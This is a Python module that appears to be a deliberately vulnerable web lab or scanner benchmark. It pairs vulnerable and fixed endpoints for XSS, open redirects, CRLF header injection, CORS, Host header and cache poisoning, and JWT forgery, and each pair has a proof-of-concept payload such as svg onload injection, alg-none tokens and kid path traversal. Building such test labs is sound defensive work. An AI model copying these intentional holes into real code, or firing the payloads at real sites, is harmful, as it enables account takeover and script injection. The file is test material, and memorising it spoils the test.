import base64, hashlib, hmac, json, re, secrets, time
from urllib.parse import quote, unquote, urlsplit
from . import core
from .core import APIKEY, CUSTOMER, MAIL, SID, UID, WEAK_KEY, pair, page, js, esc, Resp, read

# ================================================================ XSS. xss(ctx): PoC payload + the raw text that must survive
XS = ("xss.",)
def has(payload, want, **k): return lambda c: want in c(**(k or {"q": {"q": payload}})).text

@pair("xss_html_body", "xss", "results", XS, {"q": {"q": "lamp"}}, poc=has("<svg onload=alert(1)>", "<svg onload=alert(1)>"))
def f(r, v): return page("Search", "<p>Results for %s</p>" % (r.arg("q") if v else esc(r.arg("q"))))

@pair("xss_attr_double", "xss", "browse", XS, {"q": {"q": "lamp"}}, poc=has('" autofocus onfocus=alert(1) x="', 'value="" autofocus onfocus=alert(1) x=""'), note="< > encoded, quotes not")
def f(r, v):
    q = r.arg("q"); q = q.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;") if v else esc(q)
    return page("Search", '<form><input name="q" value="%s"></form>' % q)

@pair("xss_attr_single", "xss", "query", XS, {"q": {"q": "lamp"}}, poc=has("' onfocus=alert(1) autofocus x='", "value='' onfocus=alert(1) autofocus x=''"), note='< > " encoded, single quote not')
def f(r, v):
    q = esc(r.arg("q")); q = q.replace("&#x27;", "'") if v else q
    return page("Search", "<form><input name='q' value='%s'></form>" % q)

@pair("xss_attr_unquoted", "xss", "hint", XS, {"q": {"q": "lamp"}}, poc=has("x onfocus=alert(1) autofocus", "value=x onfocus=alert(1) autofocus>"), note="all of < > \" ' encoded, attribute has no quotes")
def f(r, v):
    q = esc(r.arg("q")); return page("Search", ("<form><input name=q value=%s></form>" if v else '<form><input name=q value="%s"></form>') % q)

@pair("xss_js_double", "xss", "terms", XS, {"q": {"q": "lamp"}}, poc=has('";alert(1);//', 'var q = "";alert(1);//"'), note="< > encoded, double quote not")
def f(r, v):
    q = r.arg("q"); q = q.replace("<", "&lt;").replace(">", "&gt;") if v else json.dumps(q)[1:-1].replace("<", "\\u003c")
    return page("Search", '<p>Searching</p><script>var q = "%s";\nrun(q);</script>' % q)

@pair("xss_js_script_end", "xss", "words", XS, {"q": {"q": "lamp"}}, poc=has("</script><script>alert(1)</script>", "</script><script>alert(1)</script>"), note="quotes escaped with a backslash, </script> not")
def f(r, v):
    q = r.arg("q").replace("\\", "\\\\").replace("'", "\\'").replace('"', '\\"').replace("\n", "\\n")
    return page("Search", "<p>Searching</p><script>var q = '%s';</script>" % (q if v else q.replace("<", "\\u003c")))

@pair("xss_js_backslash", "xss", "phrase", XS, {"q": {"q": "lamp"}}, poc=has("\\';alert(1)//", "var q = '\\\\';alert(1)//';"), note="quotes escaped, the backslash itself not; < > encoded")
def f(r, v):
    q = r.arg("q"); q = (q if v else q.replace("\\", "\\\\")).replace("'", "\\'").replace('"', '\\"').replace("<", "\\x3c").replace(">", "\\x3e").replace("\n", " ").replace("\r", " ")
    return page("Search", "<p>Searching</p><script>var q = '%s';</script>" % q)

@pair("xss_js_template", "xss", "topic", XS, {"q": {"q": "lamp"}}, poc=has("${alert(1)}", "`Results for ${alert(1)}`"), note="template literal: quotes, backtick and < escaped, ${ not")
def f(r, v):
    q = "".join("\\u%04x" % ord(ch) if ch in "'\"`\\<>\n\r" else ch for ch in r.arg("q"))
    return page("Search", "<p id=o></p><script>o.textContent = `Results for %s`;</script>" % (q if v else q.replace("$", "\\u0024")))

@pair("xss_comment", "xss", "archive", XS, {"q": {"q": "lamp"}}, poc=has("--><svg onload=alert(1)>", "--><svg onload=alert(1)>"))
def f(r, v): return page("Search", "<!-- cache key: %s --><p>12 results</p>" % (r.arg("q") if v else esc(r.arg("q"))))

@pair("xss_href_scheme", "xss", "support", XS, {"q": {"back": "http://localhost/list"}}, poc=has("", 'href="javascript:alert(1)"', q={"back": "javascript:alert(1)"}), note="fully encoded, scheme not checked")
def f(r, v):
    b = r.arg("back")
    if not v and not re.match(r"https?://|/(?![/\\])", b): b = "/"
    return page("Help", '<p><a href="%s">Back</a></p>' % esc(b))

@pair("xss_svg", "xss", "chart", XS, {"q": {"label": "Sales"}}, poc=has("", "<script>alert(1)</script>", q={"label": "</text><script>alert(1)</script><text>"}), note="image/svg+xml")
def f(r, v):
    l = r.arg("label"); return Resp('<svg xmlns="http://www.w3.org/2000/svg" width="90" height="20"><text y="15">%s</text></svg>' % (l if v else esc(l)), ctype="image/svg+xml")

@pair("xss_json_as_html", "xss", "suggest", XS, {"q": {"term": "lamp"}}, poc=lambda c: (lambda x: "<svg onload=alert(1)>" in x.text and "html" in x.hd["Content-Type"])(c(q={"term": "<svg onload=alert(1)>"})), note="JSON sent as text/html; the twin has application/json")
def f(r, v): return js({"term": r.arg("term"), "hits": ["lamp", "lampshade"]}, ctype="text/html; charset=utf-8" if v else "application/json")

@pair("xss_filter_script_only", "xss", "pick", XS, {"q": {"q": "lamp"}}, poc=has("<svg onload=alert(1)>", "<svg onload=alert(1)>"), note="removes script tags only")
def f(r, v): q = re.sub(r"(?i)</?script[^>]*>", "", r.arg("q")); return page("Search", "<p>Results for %s</p>" % (q if v else esc(q)))

@pair("xss_filter_strip_tags_once", "xss", "matches", XS, {"q": {"q": "lamp"}}, poc=has("<<a>svg onload=alert(1)>", "<svg onload=alert(1)>"), note="removes <...> once, not repeatedly", hard=True)
def f(r, v): q = re.sub(r"<[^<>]*>", "", r.arg("q")); return page("Search", "<p>Results for %s</p>" % (q if v else esc(q)))

@pair("xss_event_handler", "xss", "panel", XS, {"q": {"tab": "info"}}, poc=has("", "go('&#x27;+alert(1)+&#x27;')", q={"tab": "'+alert(1)+'"}), note="HTML-encoded inside onclick=\"go('...')\": the browser decodes it before running")
def f(r, v):
    t = r.arg("tab"); t = esc(t) if v else re.sub(r"\W", "", t)
    return page("Tabs", "<button onclick=\"go('%s')\">Open</button>" % t)

@pair("xss_title", "xss", "memo", XS, {"q": {"q": "lamp"}}, poc=has("</textarea><svg onload=alert(1)>", "</textarea><svg onload=alert(1)>"), note="inside <textarea>")
def f(r, v): return page("Note", "<form><textarea name=q>%s</textarea></form>" % (r.arg("q") if v else esc(r.arg("q"))))

@pair("xss_post_form", "xss", "contact", XS, {"method": "POST", "form": {"name": "Ann", "msg": "hello"}}, poc=has("", "<svg onload=alert(1)>", form={"name": "<svg onload=alert(1)>", "msg": "x"}))
def f(r, v): return page("Thanks", "<p>Thank you %s!</p>" % (r.arg("name") if v else esc(r.arg("name"))))

@pair("xss_path", "xss", "old", XS, {"sub": True, "suffix": "/page"}, also=(), poc=lambda c: "<svg/onload=alert(1)>" in c(suffix="/%3Csvg%2Fonload=alert(1)%3E").text, note="404 page prints the decoded path")
def f(r, v): return page("Not found", "<p>The page %s has moved.</p>" % (r.rest if v else esc(r.rest)), status=404)

@pair("xss_dom", "xss", "app", ("xss.",), {"q": {"tab": "news"}}, poc=lambda c: "innerHTML = '<b>' + tab" in c().text, note="location.search -> innerHTML in the page's own script")
def f(r, v):
    s = "innerHTML = '<b>' + tab + '</b>'" if v else "textContent = tab"
    return page("App", "<div id=out></div><script>\nvar tab = new URLSearchParams(location.search).get('tab');\ndocument.getElementById('out').%s;\n</script>" % s)

@pair("xss_param_name", "xss", "report", XS, {"q": {"year": "2026"}}, poc=has("", "<svg onload=alert(1)>", q={"year": "2026", "<svg onload=alert(1)>": "1"}), hard=True, note="an unknown parameter's NAME is printed")
def f(r, v):
    bad = [k for k, _ in r.qlist if k != "year"]
    return page("Report", "<p>Unknown filter: %s</p>" % (bad[0] if v else esc(bad[0])), status=400) if bad else page("Report", "<p>Report for the year.</p>")

@pair("xss_short_field", "xss", "pin", XS, {"q": {"pin": "77"}}, poc=has("", "<svg/onload=alert(1)>", q={"pin": "<svg/onload=alert(1)>"}), note="value cut at 24 characters")
def f(r, v): q = r.arg("pin")[:24]; return page("Pin", "<p>Pin %s</p>" % (q if v else esc(q)))

@pair("xss_uppercase", "xss", "voucher", XS, {"q": {"code": "ab12"}}, poc=has("", "<SVG ONLOAD=", q={"code": "<svg onload=&#97;lert(1)>"}), note="value is upper-cased")
def f(r, v): q = r.arg("code").upper(); return page("Code", "<p>Code %s</p>" % (q if v else esc(q)))

# ================================================================ open redirect
RD = ("redirect.",); OUT = "http://lab-evil.test/"
def go(u, status=302): return Resp("<a href=''>moved</a>", status, [("Location", u)])
def local(u): return re.match(r"/(?![/\\])[\w/?=&.-]*$", u) is not None
loc = lambda want, **k: (lambda c: (c(**k).hd.get("Location") or "") == want)

@pair("redir_location", "redirect", "go", RD, {"q": {"next": "/home"}}, poc=loc(OUT, q={"next": OUT}))
def f(r, v): u = r.arg("next"); return go(u if v or local(u) else "/")

@pair("redir_prefix", "redirect", "leave", RD, {"q": {"to": "http://localhost/home"}}, poc=loc("http://localhost.lab-evil.test/", q={"to": "http://localhost.lab-evil.test/"}), note="startswith('http://localhost')")
def f(r, v):
    u = r.arg("to"); h = "http://localhost"
    ok = u.startswith(h) if v else re.match(re.escape(h) + r"(:\d+)?(/|$)", u); return go(u if ok else "/")

@pair("redir_slash_check", "redirect", "jump", RD, {"q": {"path": "/home"}}, poc=loc("//lab-evil.test/", q={"path": "//lab-evil.test/"}), note="startswith('/')")
def f(r, v): u = r.arg("path"); return go(u if (u.startswith("/") if v else local(u)) else "/")

@pair("redir_backslash", "redirect", "hop", RD, {"q": {"path": "/home"}}, poc=loc("/\\lab-evil.test/", q={"path": "/\\lab-evil.test/"}), note="refuses '//' but not '/\\'")
def f(r, v): u = r.arg("path"); return go(u if (u.startswith("/") and not u.startswith("//") if v else local(u)) else "/")

@pair("redir_contains", "redirect", "ext", RD, {"q": {"u": "http://localhost/home"}}, poc=loc("http://lab-evil.test/?localhost", q={"u": "http://lab-evil.test/?localhost"}), note="'localhost' must occur somewhere")
def f(r, v): u = r.arg("u"); return go(u if ("localhost" in u if v else re.match(r"http://localhost(:\d+)?(/|$)", u)) else "/")

@pair("redir_js", "redirect", "wait", RD, {"q": {"url": "/home"}}, also=("xss.",), poc=lambda c: 'location.href = "http://lab-evil.test/"' in c(q={"url": OUT}).text, note="location.href = JSON string")
def f(r, v):
    u = r.arg("url"); u = u if v or local(u) else "/"
    return page("Redirecting", "<p>One moment</p><script>location.href = %s;</script>" % json.dumps(u).replace("<", "\\u003c"))

@pair("redir_meta", "redirect", "bye", RD, {"q": {"url": "/home"}}, also=("xss.",), poc=lambda c: 'content="0;url=http://lab-evil.test/"' in c(q={"url": OUT}).text)
def f(r, v):
    u = r.arg("url"); u = u if v or local(u) else "/"
    return Resp('<!doctype html><html><head><meta http-equiv="refresh" content="0;url=%s"></head><body>Moving</body></html>' % esc(u))

@pair("redir_refresh_header", "redirect", "done", RD, {"q": {"url": "/home"}}, poc=lambda c: OUT in (c(q={"url": OUT}).hd.get("Refresh") or ""))
def f(r, v): u = r.arg("url"); return page("Done", "<p>Saved.</p>", headers=[("Refresh", "1; url=" + (u if v or local(u) else "/"))])

@pair("redir_path", "redirect", "out", RD, {"sub": True, "suffix": "/http://localhost/home"}, poc=loc(OUT, suffix="/" + OUT), hard=True, note="target is in the path: /out/<url>")
def f(r, v): u = r.rest; return go(u if v or re.match(r"http://localhost(:\d+)?/", u) else "/")

# ================================================================ response header injection
CR = ("crlf.",)
def rawhdr(name, val): return ("%s: %s\r\n" % (name, val)).encode("utf-8", "replace")
inj = lambda **k: (lambda c: c(**k).hd.get("X-Proof") == "1")

@pair("crlf_location", "crlf", "lang", CR, {"q": {"to": "/start"}}, poc=inj(q={"to": "/start\r\nX-Proof: 1"}))
def f(r, v): u = "/home" + r.arg("to"); return Resp("", 302, raw=rawhdr("Location", u if v else quote(u, safe="/?=&")))

@pair("crlf_cookie", "crlf", "theme", CR, {"q": {"theme": "dark"}}, poc=inj(q={"theme": "dark\r\nX-Proof: 1"}))
def f(r, v): t = r.arg("theme"); return page("Theme", "<p>Saved.</p>", raw=rawhdr("Set-Cookie", "theme=" + (t if v else re.sub(r"\W", "", t))))

@pair("crlf_lf_only", "crlf", "invoice", CR, {"q": {"file": "a.txt"}}, poc=inj(q={"file": "a\nX-Proof: 1"}), note="CR removed, LF kept (Content-Disposition)")
def f(r, v): t = r.arg("file").replace("\r", ""); return Resp("x", ctype="text/plain", raw=rawhdr("Content-Disposition", "attachment; filename=" + (t if v else t.replace("\n", ""))))

@pair("crlf_path", "crlf", "secure", CR, {"sub": True, "suffix": "/start"}, poc=inj(suffix="/start%0d%0aX-Proof:%201"), note="HTTP->HTTPS style redirect with the decoded path")
def f(r, v): return Resp("", 301, raw=rawhdr("Location", "http://localhost/new/" + (r.rest if v else quote(r.rest))))

# ================================================================ CORS
CO = ("cors.",); S = {"cookies": {"sid": SID}}
def me(r, allow=None, creds=True):
    if r.cookies.get("sid") != SID: return js({"error": "sign in"}, status=401)
    h = [("Vary", "Origin"), ("Cache-Control", "private, no-store")]
    if allow: h += [("Access-Control-Allow-Origin", allow)] + ([("Access-Control-Allow-Credentials", "true")] if creds else [])
    return js({"id": UID, "email": MAIL, "api_key": APIKEY}, headers=h)
SELF = "http://localhost"
acao = lambda o: (lambda c: (lambda x: x.hd.get("Access-Control-Allow-Origin") == o and x.hd.get("Access-Control-Allow-Credentials") == "true")(c(headers={"Origin": o})))

@pair("cors_reflect", "cors", "api/me", CO, S, poc=acao("http://lab-evil.test"))
def f(r, v): o = r.headers.get("Origin") or ""; return me(r, o if v or o == SELF else None)
@pair("cors_null", "cors", "api/me2", CO, S, poc=acao("null"))
def f(r, v): o = r.headers.get("Origin") or ""; return me(r, o if o == SELF or (v and o == "null") else None)
@pair("cors_suffix", "cors", "api/me3", CO, S, poc=acao("http://evillocalhost"), note="endswith('localhost')")
def f(r, v): o = re.sub(r":\d+$", "", r.headers.get("Origin") or ""); return me(r, r.headers.get("Origin") if (o.endswith("localhost") if v else o == SELF) else None)
@pair("cors_prefix", "cors", "api/me4", CO, S, poc=acao("http://localhost.lab-evil.test"), note="startswith('http://localhost')")
def f(r, v): o = r.headers.get("Origin") or ""; return me(r, o if (o.startswith(SELF) if v else re.fullmatch(re.escape(SELF) + r"(:\d+)?", o)) else None)

# ================================================================ Host header
HO = ("host.", "cache.")
def origin(r, v):
    h = (r.headers.get("X-Forwarded-Host") or r.headers.get("Host") or "") if v else "localhost"
    return re.sub(r"[^\w.:-]", "", h)
@pair("host_reset_link", "host", "reset", HO, {"method": "POST", "form": {"email": MAIL}}, poc=lambda c: "http://lab-evil.test/reset/" in c(headers={"X-Forwarded-Host": "lab-evil.test"}).text, note="preview of the mail shows the link")
def f(r, v): return page("Mail sent", "<p>We mailed this link: <a href=\"http://%s/reset/t1\">reset</a></p>" % origin(r, v))
@pair("host_canonical", "host", "about", HO, {}, poc=lambda c: "http://lab-evil.test/" in c(headers={"Host": "lab-evil.test"}).text, note="only the Host header itself")
def f(r, v):
    h = re.sub(r"[^\w.:-]", "", r.headers.get("Host") or "") if v else "localhost"
    return page("About", '<link rel="canonical" href="http://%s/about"><script src="http://%s/app.js"></script><p>Since 1974.</p>' % (h, h))

# ================================================================ caches (a small shared cache in front of these endpoints)
CACHE = {}
def cached(key, make, ttl=30):
    hit = CACHE.get(key)
    if hit and time.time() - hit[1] < ttl: o, st, age = hit[0], "HIT", int(time.time() - hit[1])
    else: o, st, age = make(), "MISS", 0; CACHE[key] = (o, time.time())
    if len(CACHE) > 5000: CACHE.clear()
    return Resp(o.body, o.status, o.headers + [("X-Cache", st), ("Age", str(age)), ("Cache-Control", "public, max-age=30")], o.ctype)

def _dec(c):
    p = "/zz%s.css" % secrets.token_hex(3); c(suffix=p); return MAIL in c(suffix=p, cookies={}).text
@pair("cache_deception", "cache", "settings", ("cache.",), {"sub": True, "cookies": {"sid": SID}}, poc=_dec, note="/settings/x.css returns and stores the private page")
def f(r, v):
    def make():
        if r.cookies.get("sid") != SID: return page("Sign in", "<p>Please sign in.</p>", status=401)
        return page("Settings", "<p>Signed in as " + MAIL + ", customer " + CUSTOMER + ". Card ending 11.</p>")
    if r.rest and not v: return Resp("404 Not Found", 404)
    if r.path.endswith((".css", ".js", ".png", ".ico", ".svg", ".jpg")): return cached(r.path, make)
    o = make(); o.headers.append(("Cache-Control", "private, no-store")); return o

def _poi(**kw):
    def g(c):
        b = secrets.token_hex(4); k = {x: dict(y, **({"cb": b} if x == "q" else {})) for x, y in kw.items()}; k.setdefault("q", {"cb": b})
        c(**k); return "lab-evil" in c(q={"cb": b}).text
    return g
@pair("cache_unkeyed_header", "cache", "home", ("cache.",), {"q": {"v": "1"}}, also=("host.",), poc=_poi(headers={"X-Forwarded-Host": "lab-evil.test"}))
def f(r, v):
    h = re.sub(r"[^\w.:-]", "", r.headers.get("X-Forwarded-Host") or "localhost")
    return cached(r.path + "?" + r.query + ("" if v else "|" + h), lambda: page("Start", '<script src="http://%s/app.js"></script><p>Hello</p>' % h))

@pair("cache_unkeyed_param", "cache", "promo", ("cache.",), {"q": {"v": "1"}}, poc=_poi(q={"utm_content": "lab-evil"}), note="utm_* is left out of the key but printed")
def f(r, v):
    key = "&".join("%s=%s" % kv for kv in r.qlist if not (v and kv[0].startswith("utm_")))
    return cached(r.path + "?" + key, lambda: page("Promo", '<a href="/buy?src=%s">Buy</a>' % esc(r.arg("utm_content", "web"))))

# ================================================================ JWT (own HS256 / RS256)
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
unb = lambda s: base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
STRONG = secrets.token_bytes(32)
def _prime(bits):
    while True:
        n = secrets.randbits(bits) | (3 << (bits - 2)) | 1
        if any(n % p == 0 for p in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31)) or n % 65537 == 1: continue
        d, s = n - 1, 0
        while d % 2 == 0: d //= 2; s += 1
        for _ in range(8):
            x = pow(secrets.randbelow(n - 3) + 2, d, n)
            if x in (1, n - 1): continue
            for _ in range(s - 1):
                x = x * x % n
                if x == n - 1: break
            else: break
        else: return n
_p, _q = _prime(1024), _prime(1024); N, E, D = _p * _q, 65537, pow(65537, -1, (_p - 1) * (_q - 1))
PRE = bytes.fromhex("3031300d060960864801650304020105000420")
def _em(m): h = PRE + hashlib.sha256(m).digest(); return int.from_bytes(b"\0\1" + b"\xff" * (256 - 3 - len(h)) + b"\0" + h, "big")
rs_sign = lambda m: pow(_em(m), D, N).to_bytes(256, "big")
rs_ok = lambda m, s, n=N, e=E: len(s) == 256 and pow(int.from_bytes(s, "big"), e, n) == _em(m)
hs = lambda m, k: hmac.new(k, m, hashlib.sha256).digest()
def _der(tag, b): l = len(b); return bytes([tag]) + (bytes([l]) if l < 128 else b"\x82" + l.to_bytes(2, "big")) + b
def pem():
    i = lambda x: _der(2, b"\0" + x.to_bytes((x.bit_length() + 7) // 8, "big") if x.bit_length() % 8 == 0 else x.to_bytes((x.bit_length() + 7) // 8, "big"))
    spki = _der(0x30, bytes.fromhex("300d06092a864886f70d0101010500") + _der(3, b"\0" + _der(0x30, i(N) + i(E))))
    t = base64.b64encode(spki).decode(); return "-----BEGIN PUBLIC KEY-----\n" + "\n".join(t[k:k + 64] for k in range(0, len(t), 64)) + "\n-----END PUBLIC KEY-----\n"
PEM = pem(); JWK = {"kty": "RSA", "n": b64(N.to_bytes(256, "big")), "e": b64(b"\1\0\1"), "alg": "RS256", "use": "sig", "kid": "k1"}
def token(alg="HS256", key=STRONG, exp=3 * 365 * 86400, claims=None, **hd):
    m = (b64(json.dumps({"alg": alg, "typ": "JWT", **hd}).encode()) + "." + b64(json.dumps({"sub": str(UID), "role": "user", "exp": int(time.time()) + exp, **(claims or {})}).encode())).encode()
    return m.decode() + "." + b64({"HS256": lambda: hs(m, key), "RS256": lambda: rs_sign(m), "none": lambda: b""}[alg]())
def decode(t):
    h, p, s = t.split("."); return json.loads(unb(h)), json.loads(unb(p)), unb(s), (h + "." + p).encode()
def account(r, check, t=None):
    a = r.headers.get("Authorization") or ""; t = t if t is not None else (a[7:] if a.startswith("Bearer ") else "")
    try: h, p, s, m = decode(t); ok = check(h, p, s, m)
    except Exception: ok = False
    return js({"sub": p["sub"], "email": MAIL, "role": p.get("role"), "orders": [11, 12]}) if ok else js({"error": "invalid token"}, status=401)
live = lambda p: p.get("exp", 0) > time.time()
bear = lambda t: {"headers": {"Authorization": "Bearer " + t}}
def jw(id, good, bad, strict, forged, note="", expect=("jwt.",)):
    """bad / strict: the two verifiers. forged(): a token an attacker can make."""
    pair(id, "jwt", "api/" + id, expect, bear(good()), poc=lambda c: c(**bear(forged())).status == 200 and c(**bear("x.y.z")).status == 401, note=note)(
        lambda r, v: account(r, bad if v else strict))
HSS = lambda h, p, s, m: h["alg"] == "HS256" and hmac.compare_digest(s, hs(m, STRONG)) and live(p)
RSS = lambda h, p, s, m: h["alg"] == "RS256" and rs_ok(m, s) and live(p)
jw("jwt_none", token, lambda h, p, s, m: live(p) and (h["alg"].lower() == "none" or HSS(h, p, s, m)), HSS, lambda: token("none"))
jw("jwt_unverified", token, lambda h, p, s, m: live(p) and h["alg"] == "HS256", HSS, lambda: token(key=b"zz"))
jw("jwt_weak_secret", lambda: token(key=WEAK_KEY), lambda h, p, s, m: h["alg"] == "HS256" and s == hs(m, WEAK_KEY) and live(p), lambda h, p, s, m: False, lambda: token(key=WEAK_KEY, claims={"role": "admin"}))
jw("jwt_expired", lambda: token(exp=-9 * 86400), lambda h, p, s, m: h["alg"] == "HS256" and s == hs(m, STRONG), HSS, lambda: token(exp=-400))
jw("jwt_kid_path", lambda: token(kid="keys/main.key"), lambda h, p, s, m: live(p) and h["alg"] == "HS256" and s == hs(m, STRONG if h["kid"] == "keys/main.key" else b"" if re.search(r"(^|/)dev/null$", h["kid"]) else read(h["kid"]).encode()),
   lambda h, p, s, m: h["kid"] == "keys/main.key" and HSS(h, p, s, m), lambda: token(key=b"", kid="../../../../dev/null"))
jw("jwt_confusion", lambda: token("RS256", kid="k1"), lambda h, p, s, m: live(p) and (s == hs(m, PEM.encode()) if h["alg"] == "HS256" else RSS(h, p, s, m)), RSS, lambda: token("HS256", key=PEM.encode()), note="key is public at /.well-known/jwks.json")
def _forge_jwk(): return token("RS256", jwk=JWK)
jw("jwt_embedded_jwk", lambda: token("RS256", kid="k1"), lambda h, p, s, m: live(p) and h["alg"] == "RS256" and ("jwk" in h and rs_ok(m, s, int.from_bytes(unb(h["jwk"]["n"]), "big"), int.from_bytes(unb(h["jwk"]["e"]), "big")) or "jwk" not in h and rs_ok(m, s)), lambda h, p, s, m: "jwk" not in h and RSS(h, p, s, m), _forge_jwk, note="PoC key is the lab's own; the verifier trusts whatever key the header carries")
# the twin of jwt_weak_secret needs a token it accepts
_w = core.EPS["/b/api/jwt_weak_secret"]; _w.spec = bear(token()); _w.fn = lambda r: account(r, HSS)
# the twin of jwt_expired holds a live token: an expired one would only give 401
_x = core.EPS["/b/api/jwt_expired"]; _x.spec = bear(token())
@pair("jwt_cookie_none", "jwt", "dashboard", ("jwt.",), {"cookies": {"auth": token()}}, poc=lambda c: "orders" in c(cookies={"auth": token("none")}).text and "orders" not in c(cookies={"auth": "x"}).text, note="same as jwt_none, token in a cookie")
def f(r, v): return account(r, (lambda h, p, s, m: live(p) and (h["alg"].lower() == "none" or HSS(h, p, s, m))) if v else HSS, r.cookies.get("auth", ""))

for _p0 in "ab": core.EPS["/%s/api/jwt_none" % _p0].expect = ("jwt.alg_none",)
for _p0 in "ab": core.EPS["/%s/api/jwt_unverified" % _p0].expect = ("jwt.signature_not_verified",)
for _p0 in "ab": core.EPS["/%s/api/jwt_weak_secret" % _p0].expect = ("jwt.weak_secret",)
for _p0 in "ab": core.EPS["/%s/api/jwt_expired" % _p0].expect = ("jwt.expired_accepted",)
for _p0 in "ab": core.EPS["/%s/api/jwt_kid_path" % _p0].expect = ("jwt.kid_path",)
for _p0 in "ab": core.EPS["/%s/api/jwt_confusion" % _p0].expect = ("jwt.key_confusion",)
for _p0 in "ab": core.EPS["/%s/api/jwt_embedded_jwk" % _p0].expect = ("jwt.embedded_jwk",)
for _p0 in "ab": core.EPS["/%s/dashboard" % _p0].expect = ("jwt.alg_none",)
